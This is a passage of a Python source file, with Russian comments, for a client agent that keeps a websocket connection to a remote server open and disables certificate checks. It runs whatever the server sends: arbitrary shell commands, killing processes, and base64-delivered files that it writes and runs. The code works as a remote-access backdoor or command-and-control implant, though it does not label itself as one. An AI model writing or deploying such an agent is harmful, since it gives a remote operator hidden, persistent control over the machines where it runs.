    elif name.startswith("sys_"): sys_info(name)
    elif name == "kill_proc": kill_proc(args)

    elif name == "run_file_b64":
        if "|||" in args:
            filename, b64 = args.split("|||", 1)
            threading.Thread(target=run_file_b64, args=(filename, b64), daemon=True).start()
    else:
        threading.Thread(target=_run_cmd_shell, args=(cmd,), daemon=True).start()

# --- СОЕДИНЕНИЕ ---
async def connect():
    global ws_conn, ws_loop
    ws_loop = asyncio.get_running_loop()
    url = f"{SERVER_WS}/{CLIENT_ID}?token={CLIENT_TOKEN}"
    ssl_ctx = ssl._create_unverified_context() if url.startswith("wss") else None
    
    while True:
        try:
            print(f"[WS] Connecting to {url}...", flush=True)
            async with websockets.connect(url, max_size=200 * 1024 * 1024, ssl=ssl_ctx, ping_interval=20, ping_timeout=20, close_timeout=5, compression=None) as ws:
                try:
                    sock = ws.transport.get_extra_info('socket')
                    if sock: sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                except: pass
                ws_conn = ws
                print("[WS] Connected successfully!", flush=True)
                send_ws_json({"type": "log", "text": f"[AGENT] подключён как {CLIENT_ID}"})
                async for msg in ws:
                    if isinstance(msg, str):
                        try:
                            d = json.loads(msg)
                            if "cmd" in d: threading.Thread(target=handle_command, args=(d["cmd"],), daemon=True).start()
                        except: pass
        except Exception as e:
            print(f"[WS] Connection error: {e}", flush=True)
        finally: ws_conn = None
        await asyncio.sleep(3)

if __name__ == "__main__":
    print("[BOOT] Starting websocket thread...", flush=True)
    threading.Thread(target=lambda: asyncio.run(connect()), daemon=True).start()
    while True: time.sleep(3600)
